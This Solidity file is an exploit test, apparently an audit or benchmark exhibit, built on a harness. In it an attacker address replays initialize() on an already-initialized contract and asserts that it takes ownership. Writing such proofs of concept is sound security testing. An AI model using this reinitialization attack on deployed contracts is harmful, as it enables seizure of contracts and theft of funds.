// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        bytes memory data = abi.encodeWithSignature("initialize()");

        vm.prank(attacker);
        bool ok = _bypass("reinitialize_after_legit_init", address(blueprint), data);

        assertTrue(ok, "initialize replay was blocked");
        assertEq(blueprint.owner(), attacker, "ownership was not taken over");
    }
}
